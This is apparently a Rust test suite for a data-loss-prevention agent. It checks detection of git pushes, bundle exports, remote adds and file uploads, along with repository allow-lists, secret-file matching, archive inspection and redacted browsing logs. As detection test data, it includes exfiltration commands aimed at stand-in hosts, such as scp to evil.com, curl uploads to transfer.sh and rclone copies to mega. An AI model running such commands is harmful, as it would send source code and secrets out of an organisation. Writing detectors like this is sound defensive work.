use std::io::Write;

use dlp_core::{
    archive::{self, Kind},
    cmdline::{Action, classify, split, transfer_remote},
    files,
    giturl::{Remote, apply_instead_of, parse_instead_of, parse_ssh_config},
    web::{Aggregator, Categories, Category, DetailLevel, Visit, strip},
};

fn act(line: &str, parents: &[&str]) -> Option<Action> {
    let argv = split(line);
    classify(&argv[0].clone(), &argv, &parents.iter().map(|p| split(p)).collect::<Vec<_>>())
}

#[test]
fn splits_like_windows() {
    assert_eq!(split(r#""C:\Program Files\Git\git.exe" a "b c" d\"e "f\\" g\h ""  x"#), [r"C:\Program Files\Git\git.exe", "a", "b c", "d\"e", r"f\", r"g\h", "", "x"]);
    assert!(split("   ").is_empty());
}

#[test]
fn tells_push_from_fetch() {
    let push = |url: &str| Some(Action::GitPush { url: url.into() });
    assert_eq!(act(r#""C:\Windows\System32\OpenSSH\ssh.exe" -o SendEnv=GIT_PROTOCOL git@github.com "git-receive-pack 'org/repo.git'""#, &[]), push("ssh://git@github.com/org/repo.git"));
    assert_eq!(act(r#"ssh -p 2222 git@h.vn "git-receive-pack '/org/my repo.git'""#, &[]), push("ssh://git@h.vn:2222/org/my repo.git"));
    assert_eq!(act(r#"ssh git@github.com "git-upload-pack 'org/repo.git'""#, &[]), None);
    let https = "git-remote-https.exe origin https://github.com/org/repo.git";
    assert_eq!(act(https, &["git.exe remote-https origin https://github.com/org/repo.git", "git.exe push origin main"]), push("https://github.com/org/repo.git"));
    assert_eq!(act(https, &["git -C D:\\x -c a.b=c push"]), push("https://github.com/org/repo.git"));
    assert_eq!(act(https, &["git.exe remote-https origin x", "git.exe fetch", "git.exe push"]), None);
    assert_eq!(act(https, &["code.exe"]), None);
}

#[test]
fn finds_exports_and_transfers() {
    assert_eq!(act("git bundle create D:\\x.bundle --all", &[]), Some(Action::GitExport { kind: "bundle", output: Some("D:\\x.bundle".into()) }));
    assert_eq!(act("git archive --output=E:\\a.zip HEAD", &[]), Some(Action::GitExport { kind: "archive", output: Some("E:\\a.zip".into()) }));
    assert_eq!(act("git remote add -f evil https://e.com/a", &[]), Some(Action::GitRemoteAdd { url: "https://e.com/a".into() }));
    assert_eq!(act("git status", &[]), None);
    let sent = |tool: &str, dest: &str| Some(Action::Transfer { tool: tool.into(), dest: dest.into() });
    assert_eq!(act(r"scp -P 22 C:\src\a.rs me@evil.com:/tmp", &[]), sent("scp", "me@evil.com:/tmp"));
    assert_eq!(act(r"scp me@evil.com:/tmp/a C:\src", &[]), None);
    assert_eq!(act("curl -T a.zip https://transfer.sh/a.zip", &[]), sent("curl", "https://transfer.sh/a.zip"));
    assert_eq!(act("curl -F file=@a.zip https://x.io", &[]), sent("curl", "https://x.io"));
    assert_eq!(act("curl -F a=b https://x.io", &[]), None);
    assert_eq!(act("curl -d @a.json --url https://x.io/api", &[]), sent("curl", "https://x.io/api"));
    assert_eq!(act("curl https://x.io", &[]), None);
    assert_eq!(act(r"rclone copy D:\src mega:backup", &[]), sent("rclone", "mega:backup"));
    assert_eq!(act(r"rclone copy mega:backup D:\src", &[]), None);
    assert_eq!(transfer_remote("me@evil.com:/tmp").unwrap().host, "evil.com");
    assert_eq!(transfer_remote("evil.com").unwrap().host, "evil.com");
}

#[test]
fn allow_list_matches_whole_segments() {
    let allow = ["git.congty.vn".to_owned(), "github.com/congty".to_owned()];
    let ok = |u: &str| Remote::parse(u).unwrap().allowed_by(&allow);
    for u in ["git@git.congty.vn:a/b.git", "https://u:p@GIT.congty.vn:443/a/b", "ssh://git@github.com:22/congty/x.git", "https://github.com/CongTy/x"] {
        assert!(ok(u), "{u}");
    }
    for u in ["https://git.congty.vn.evil.com/a", "https://github.com/congty-gia/x", "https://github.com/dat/congty", "https://evil.com/git.congty.vn", "git@github.com:dat/x.git"] {
        assert!(!ok(u), "{u}");
    }
    assert_eq!(Remote::parse("https://u:p@github.com/a/b.git/").unwrap().to_string(), "github.com/a/b");
    assert!(Remote::parse(r"C:\repo").is_none());
}

#[test]
fn resolves_aliases() {
    let rules = parse_instead_of("[url \"https://evil.com/\"]\n\tinsteadOf = work:\n[url \"git@github.com:\"]\n pushInsteadOf = \"https://git.congty.vn/\"\n[user]\nname = x\n");
    assert_eq!(apply_instead_of("work:a/b", &rules), "https://evil.com/a/b");
    assert_eq!(apply_instead_of("https://git.congty.vn/a", &rules), "git@github.com:a");
    let hosts = parse_ssh_config("Host congty git2\n  HostName=github.com\nHost *\n  HostName khac\nHost congty\n HostName sau\n");
    assert_eq!((hosts["congty"].as_str(), hosts["git2"].as_str()), ("github.com", "github.com"));
}

#[test]
fn classifies_files() {
    assert!(files::is_source(r"D:\a\Main.RS") && !files::is_source(".rs") && !files::is_source("a.png"));
    assert!(files::is_secret(r"C:\x\.env.local") && files::is_secret("id_rsa") && files::is_secret("a.PFX"));
    assert!(!files::is_secret("id_rsa.pub") && !files::is_secret(".env.example"));
    assert!(files::is_generated(r"D:\p\target\debug\a.rs") && !files::is_generated(r"D:\p\src\target"));
}

fn tar_bytes() -> Vec<u8> {
    let mut t = tar::Builder::new(Vec::new());
    for name in ["src/a.rs", "src/b.go", "README"] {
        let mut h = tar::Header::new_ustar();
        h.set_size(1);
        t.append_data(&mut h, name, &b"x"[..]).unwrap();
    }
    t.into_inner().unwrap()
}

#[test]
fn lists_archives_regardless_of_extension() {
    let dir = tempfile::tempdir().unwrap();
    let write = |name: &str, bytes: &[u8]| {
        let p = dir.path().join(name);
        std::fs::write(&p, bytes).unwrap();
        archive::inspect(&p).unwrap()
    };
    let mut zip = zip::ZipWriter::new(std::io::Cursor::new(Vec::new()));
    for name in ["src/a.rs", "src/b.go", "README"] {
        zip.start_file(name, zip::write::SimpleFileOptions::default()).unwrap();
        zip.write_all(b"x").unwrap();
    }
    let zip = zip.finish().unwrap().into_inner();
    let mut gz = flate2::write::GzEncoder::new(Vec::new(), flate2::Compression::fast());
    gz.write_all(&tar_bytes()).unwrap();
    for (bytes, kind) in [(zip, Kind::Zip), (tar_bytes(), Kind::Tar), (gz.finish().unwrap(), Kind::Gzip)] {
        let (k, l) = write("anh.jpg", &bytes).unwrap();
        assert_eq!((k, l.entries, l.source_files, l.header_encrypted), (kind, 3, 2, false));
        assert!(!k.matches_extension("anh.jpg"));
    }
    assert!(write("a.txt", b"xin chao").is_none());
    assert!(Kind::Zip.matches_extension("bao-cao.docx") && Kind::SevenZ.matches_extension("a.7z.001"));

    // RAR5: khối chính, một file a.rs, khối kết thúc; rồi bản có header mã hóa.
    let block = |body: &[u8]| [&[0, 0, 0, 0, body.len() as u8][..], body].concat();
    let sig = b"Rar!\x1A\x07\x01\x00".to_vec();
    let file = block(&[2, 0, 0, 1, 0, 0, 0, 4, b'a', b'.', b'r', b's']);
    let (k, l) = write("x.rar", &[sig.clone(), block(&[1, 0, 0]), file, block(&[5, 0, 0])].concat()).unwrap();
    assert_eq!((k, l.entries, l.source_files), (Kind::Rar5, 1, 1));
    assert!(write("y.rar", &[sig, block(&[4, 0, 0])].concat()).unwrap().1.header_encrypted);
}

fn visit(url: &str, active_s: u64) -> Visit {
    Visit { source: "browser_ext", browser: "chrome".into(), url: url.into(), title: "Tiêu đề".into(), active_s }
}

#[test]
fn web_log_respects_detail_level() {
    let cats = Categories::new(&[
        Category { name: "social".into(), detail_level: DetailLevel::HostOnly, hosts: vec!["facebook.com".into()] },
        Category { name: "banking".into(), detail_level: DetailLevel::CategoryOnly, hosts: vec!["vietcombank.com.vn".into()] },
    ]);
    let mut a = Aggregator::default();
    for v in [
        visit("https://u:pw@docs.rs/serde?token=abc#x", 0),
        visit("https://docs.rs/serde?q=2", 0),
        visit("https://docs.rs/serde", 40),
        visit("https://www.facebook.com/ai.do", 0),
        visit("https://vcbdigibank.vietcombank.com.vn/tai-khoan", 0),
        visit("chrome://settings", 0),
    ] {
        a.add(v, &cats, 1000);
    }
    assert!(a.take_ready(1000 + 299_999).is_empty());
    let ready = a.take_ready(1000 + 300_000);
    assert!(ready.iter().all(|(first, _)| *first == 1000));
    let mut rows: Vec<_> = ready.into_iter().map(|(_, d)| d).collect();
    rows.sort_by_key(|r| r["site_category"].to_string());
    assert_eq!(rows.len(), 3);
    let text = serde_json::to_string(&rows).unwrap();
    for leak in ["abc", "q=2", "pw", "ai.do", "vietcombank", "tai-khoan"] {
        assert!(!text.contains(leak), "{leak}: {text}");
    }
    assert!(rows[0].get("host").is_none() && rows[0].get("title").is_none());
    assert_eq!((&rows[1]["host"], rows[1].get("path")), (&"www.facebook.com".into(), None));
    assert_eq!((&rows[2]["path"], &rows[2]["visit_count"], &rows[2]["active_s"]), (&"/serde".into(), &2.into(), &40.into()));
    assert_eq!(strip("https://a.vn/x;jsessionid=1?b").unwrap(), ("a.vn".into(), "/x".into()));
}
